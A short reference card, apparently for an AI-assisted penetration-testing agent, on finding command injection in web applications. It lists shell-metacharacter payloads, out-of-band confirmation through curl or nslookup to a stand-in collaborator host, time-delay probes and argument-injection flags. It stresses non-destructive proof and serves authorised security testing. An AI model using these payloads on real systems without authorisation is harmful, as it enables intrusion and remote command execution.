# CARD: command-injection

**Oracle:** your input reaches a shell/OS command — proven by an OOB callback from
the server, a controlled time delay, or command output returned. (RCE-grade; see
also the rce card.)

**Top moves (highest signal first):**
1. Inject metacharacters into params that feed system calls: `;id`, `|id`,
   `` `id` ``, `$(id)`, `%0aid`, `&&id`, newline — in filename/path/ping/dns/
   convert/archive/export features.
2. Confirm blind via OOB: `;nslookup <token>.collab` / `;curl <token>.collab` and
   watch for a hit FROM the server's IP.
3. Time-based when no OOB/output: `;sleep 5` (and `||ping -c5 127.0.0.1`) —
   repeatable delay only.
4. Argument injection (not full shell): a flag you can smuggle into the invoked
   binary (`-o`, `--output`, `@file`) can still leak/write.

**Confirm, don't theorize:** an OOB interaction from the target, a repeatable
delay, or returned output — minimal, NON-destructive (id/hostname/dns only). STOP
at proof; never write/delete.

**Depth on demand:** `rag_search(source="arsenal", impact="command-injection")`.
